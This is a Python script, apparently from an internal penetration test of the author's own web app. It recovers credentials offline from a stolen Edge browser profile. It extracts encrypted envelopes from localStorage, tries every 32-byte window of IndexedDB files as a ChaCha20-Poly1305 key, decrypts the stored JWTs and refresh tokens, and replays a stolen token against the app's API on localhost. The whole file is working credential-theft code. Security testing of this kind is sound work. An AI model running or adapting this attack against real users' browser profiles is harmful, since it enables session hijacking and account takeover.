#!/usr/bin/env python3
"""v1.11.4 全端攻击验证重做 — Web 浏览器 profile 离线磁盘攻击。

只从磁盘上的 Edge profile 还原凭据（不读取进程内存、不用抓包里的密钥）：
  1. localStorage LevelDB 里的密文信封（JSON: nonce/ciphertext）
  2. IndexedDB LevelDB 中逐 32B 窗口作为候选 DEK，试解信封直到认证通过
  3. 解出 JWT / refresh_token，并用 JWT 调服务端 API 验证可用
"""
import base64
import json
import os
import re
import sys

import requests
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305

PROFILE = sys.argv[1] if len(sys.argv) > 1 else "/tmp/jfattack2/web_profile_stolen"
OUT = "/tmp/jfattack2"
SERVER = "http://127.0.0.1:8989"


def walk_files(root, sub):
    base = os.path.join(root, sub)
    for dp, _, fns in os.walk(base):
        for fn in fns:
            yield os.path.join(dp, fn)


def extract_envelopes():
    envs = []
    for fp in walk_files(PROFILE, "Default/Local Storage"):
        data = open(fp, "rb").read()
        for text in (data.decode("latin-1"), data.decode("utf-16-le", "ignore")):
            for m in re.finditer(r'\{"v":1,"nonce":"([^"]+)","ciphertext":"([^"]+)"\}', text):
                try:
                    envs.append({"nonce": m.group(1), "ciphertext": m.group(2), "file": fp})
                except Exception:
                    pass
    # 去重
    seen = set()
    out = []
    for e in envs:
        key = (e["nonce"], e["ciphertext"])
        if key not in seen:
            seen.add(key)
            out.append(e)
    return out


def candidate_keys():
    for fp in walk_files(PROFILE, "Default/IndexedDB"):
        data = open(fp, "rb").read()
        for off in range(0, len(data) - 31):
            yield data[off:off + 32], fp, off


def main():
    envs = extract_envelopes()
    print(f"envelopes_found={len(envs)}")
    found = None
    for key, fp, off in candidate_keys():
        for env in envs:
            try:
                pt = ChaCha20Poly1305(key).decrypt(
                    base64.b64decode(env["nonce"]), base64.b64decode(env["ciphertext"]), None)
                obj = json.loads(pt)
                found = {"dek_b64": base64.b64encode(key).decode(), "key_file": fp,
                         "key_offset": off, "plaintext": obj}
                print("DECRYPT_OK", json.dumps(found, ensure_ascii=False)[:200])
                break
            except Exception:
                continue
        if found:
            break
    if not found:
        print("NO_KEY_FOUND")
        return 1
    # 枚举所有可解密条目
    items = {}
    for env in envs:
        try:
            pt = ChaCha20Poly1305(base64.b64decode(found["dek_b64"])).decrypt(
                base64.b64decode(env["nonce"]), base64.b64decode(env["ciphertext"]), None)
            items[env["file"] + "@" + env["nonce"][:8]] = json.loads(pt)
        except Exception:
            pass
    tokens = [v for v in items.values() if isinstance(v, str) and v.count(".") == 2 and len(v) > 100]
    print(f"decrypted_items={len(items)} jwt_like={len(tokens)}")
    for k, v in items.items():
        sv = str(v)
        print("ITEM", k, ("JWT" if isinstance(v, str) and v.count(".") == 2 else sv[:60]))
    result = {"dek_b64": found["dek_b64"], "key_offset": found["key_offset"], "items": items}
    if tokens:
        token = tokens[0]
        # 用窃取的 JWT 调 API（新会话 + 加密请求）验证
        sys.path.insert(0, "/tmp/jfattack2")
        import importlib.util
        spec = importlib.util.spec_from_file_location(
            "sa", "/home/tanjun/文档/code/jflove/文档记录/测试报告/v1.11.4-全端客户端攻击面-重做-证据/attack_kit/server_attack.py")
        sa = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(sa)
        s = sa.Session.__new__(sa.Session)
        # 复用 Session 初始化逻辑
        sa.Session.__init__(s)
        r = s.send("GET", "/api/v1/files/disks", {"token": token})
        try:
            data = s.decrypt(r)
        except Exception:
            data = r.text[:200]
        print(f"STOLEN_TOKEN_API status={r.status_code} data={str(data)[:160]}")
        result["api_status"] = r.status_code
        result["api_data"] = data
        result["stolen_token"] = token
    json.dump(result, open(OUT + "/web_offline_attack_result.json", "w", encoding="utf-8"),
              ensure_ascii=False, indent=1)
    return 0


if __name__ == "__main__":
    sys.exit(main())
